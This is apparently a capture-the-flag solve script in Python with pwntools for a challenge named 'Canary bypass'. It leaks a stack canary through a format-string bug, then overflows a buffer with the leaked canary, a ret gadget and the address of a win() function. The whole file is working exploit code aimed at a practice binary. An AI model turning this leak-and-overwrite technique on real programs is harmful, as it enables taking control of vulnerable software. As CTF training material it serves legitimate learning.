"""08 Canary bypass: leak the canary with the format-string bug, then overflow and write it back unchanged."""
from common import start, chall, step, show, done, find_flag, protections
from pwn import p64, u64, ROP
import re
import subprocess

elf, path, _ = chall("08")
show("protections", protections(elf))
step("Layout from the disassembly of vuln(): canary at rbp-0x8, buffer address loaded before fgets")
asm = subprocess.run(["objdump", "-d", "-M", "intel", "--no-show-raw-insn", path], capture_output=True, text=True).stdout
vuln = asm.split("<vuln>:")[1].split("\n\n")[0]
canary_slot = int(re.search(r"mov +QWORD PTR \[rbp-(0x[0-9a-f]+)\],rax", vuln).group(1), 16)
buf = int(re.search(r"lea +rax,\[rbp-(0x[0-9a-f]+)\]", vuln).group(1), 16)
show("buffer at rbp-", hex(buf))
show("canary at rbp-", hex(canary_slot))
step("Find the printf argument index of the canary: leak %N$p and look for a word ending in 00")
_, io = start("08")
fmt = " ".join(f"%{i}$p" for i in range(6, 24)).encode()
io.sendlineafter(b"Name: ", fmt[:70])
words = io.recvuntil(b"message: ").split(b"Hi ")[1].split(b"Now")[0].split()
# the canary is a random 64-bit value whose lowest byte is 0x00 (and it is not a stack/libc/code address)
cands = [(i, int(w, 16)) for i, w in zip(range(6, 24), words) if w.startswith(b"0x")]
canary = next(v for i, v in cands if v & 0xff == 0 and v > 0xffffffffffff and (v >> 40) not in (0x7f, 0x7e, 0x55, 0x56))
idx = next(i for i, v in cands if v == canary)
show(f"canary (%{idx}$p)", hex(canary))
win = elf.symbols["win"]
ret = ROP(elf).find_gadget(["ret"])[0]
payload = b"A" * (buf - canary_slot) + p64(canary) + b"B" * 8 + p64(ret) + p64(win)
step("Overflow: padding to the canary, the canary itself, saved rbp, then ret + win")
io.sendline(payload)
out = io.recvall(timeout=3)
show("program output", out)
done(find_flag(out))
